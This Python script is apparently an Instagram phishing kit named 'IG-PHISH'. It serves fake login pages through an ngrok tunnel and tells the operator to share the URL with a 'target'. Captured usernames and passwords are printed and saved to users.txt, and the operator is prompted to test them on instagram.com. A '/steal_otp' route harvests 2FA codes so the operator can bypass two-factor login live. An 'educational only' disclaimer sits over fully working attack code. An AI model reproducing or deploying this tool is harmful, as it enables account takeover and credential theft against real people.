from rich import print


def style():
    print("""[bold yellow]
██╗ ██████╗       ██████╗ ██╗  ██╗██╗███████╗██╗  ██╗
██║██╔════╝       ██╔══██╗██║  ██║██║██╔════╝██║  ██║
██║██║  ███╗█████╗██████╔╝███████║██║███████╗███████║
██║██║   ██║╚════╝██╔═══╝ ██╔══██║██║╚════██║██╔══██║
██║╚██████╔╝      ██║     ██║  ██║██║███████║██║  ██║
╚═╝ ╚═════╝       ╚═╝     ╚═╝  ╚═╝╚═╝╚══════╝╚═╝  ╚═╝
                                      [bold green]v1.1               """)

    
    from rich.console import Console
    from rich.text import Text
    import time

    console = Console()

    lines = [
        "╔══════════════════════════════════════╗",
        "║                                      ║",
        "║   AUTHOR    : Basant                 ║",
        "║   YOUTUBE   : T1UE                   ║",
        "║   INSTAGRAM : baysawnt               ║",
        "║                                      ║",
        "╚══════════════════════════════════════╝"
    ]

    for i, line in enumerate(lines):

        if i in (0, 1, 5, 6):
            for char in line:
                console.print(char, style="bright_white", end="")
                time.sleep(0.02)

        else:
            label, answer = line.split(":", 1)

            console.print(label, style="bold yellow", end="")
            console.print(":", style="bold red", end="")
            console.print(answer, style="bold green", end="")

        console.print()
    time.sleep(2)

    disclaimer = [
    ("[!] EDUCATIONAL PROJECT ONLY\n", "bold bright_yellow"),
    ("This project demonstrates how phishing attacks work\n", "white"),
    ("and how users can identify suspicious login pages.\n", "white"),
    ("Do not use this project to collect real credentials,\n", "bold bright_red"),
    ("access accounts, or target people without permission.\n", "bold bright_red"),
    ("Use only locally generated test data and authorized labs.\n", "bright_cyan"),
]

    for message, color in disclaimer:
        for char in message:
            console.print(char, style=color, end="")
            time.sleep(0.05)
    print("")
    time.sleep(2)
    print("[bold red][+] [bold white]Starting...")
    global port
    # port = 5001
    time.sleep(1.5)
    print("[cyan][?] [bold white]Enter port (default : 5001)", end="")
    port = input()
    if port == "":
        port = "5001"
    time.sleep(2)
    print("[bold magenta][+] [bold cyan]Creating tunnel...")

import requests
import logging
import subprocess
from flask import Flask, request, render_template
import threading
from flask import session
import time

# from threading import Thread
# from queue import Queue

# input_queue = Queue()

# def terminal_input():
#     value = input("Enter value: ")
#     input_queue.put(value)

app = Flask(__name__)
# app.secret_key = "some-random-secret"


@app.route("/", methods=["GET", "POST"])
def home():

    if request.method == "POST":
        username = request.form.get("username", "")
        password = request.form.get("password", "")

        print("[bold red]\n========== NEW TARGET ==========")
        print(f"[bold magenta]Username [bold yellow]: [bold white]{username}")
        print(f"[bold magenta]Password [bold yellow]: [bold white]{password}")
        print("[bold red]================================\n", end="")
        # global choice
        # choice = input("Continue? (yes/no): ").lower().strip()
        with open("users.txt", "a") as file:
            file.write(f"\nUsername : {username}, Password : {password}")
            print("[bold white][+] Saved to 'users.txt' file")
        print("[bold red][!] [bold green]Go to 'instagram.com' and check whether the details are correct or not")

        return render_template("processing.html")

    return render_template("index.html")


# choice = input("Continue? (yes/no): ").lower().strip()

@app.route("/process")
def process():

    print("""
[bold green][0] [bold blue]Correct password & no 2FA
[bold green][1] [bold blue]Correct password but 2FA
[bold green][2] [bold blue]Wrong password / username

[bold red][?] [bold cyan]What do you think : 
""", end="")

    choice = input("")

    if choice == "0":
        return render_template("success.html")
    if choice == "1":
        print("[bold red][!] [bold green]Go to 'instagram.com' and send the 2FA code to the target or OTP to login")
        return render_template("ask_otp.html")
    if choice == "2":
        return render_template("failed.html")

    return render_template("processing.html")

@app.route("/steal_otp", methods=["POST"])
def verify():
    otp = request.form.get("otp")
    print("[bold red]======= OTP RECEIVED ======")
    print("[bold cyan][+] [bold green]Received OTP:", otp)
    print("[bold red]===========================")

    print("[bold red][!] [bold green]Go to 'instagram.com' and check whether the OTP is correct or not")

    print("""
[bold magenta][0] [bold yellow]User entered correct OTP!
[bold magenta][1] [bold yellow]User entered wrong OTP

[bold red][?] [bold cyan]What do you think : 
""", end="")
    choice = input("")

    if choice == "0":
        return render_template("success.html")
    if choice == "1":
        return render_template("failed.html")
    
    return render_template("ask_otp.html")

@app.before_request
def user_connected():
    print(f"[bold red][+] [bold white]Target interacted with the link!")

if __name__ == "__main__":
    from waitress import serve
    subprocess.run(["clear"])
    style()
    ngrok = subprocess.Popen(
    ["ngrok", "http", port],
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL

)
    time.sleep(5)

    url = requests.get("http://127.0.0.1:4040/api/tunnels").json()

    for tunnel in url["tunnels"]:
        if tunnel["proto"] == "https":
            ngrok_url = tunnel["public_url"]
            print("[bold red][!] [bold green]Share this URL to the Target - ", ngrok_url)
            break
    log = logging.getLogger("werkzeug")
    log.setLevel(logging.ERROR)
    # app.run(host="0.0.0.0", port=int(port))
    serve(app, host="127.0.0.1", port=int(port))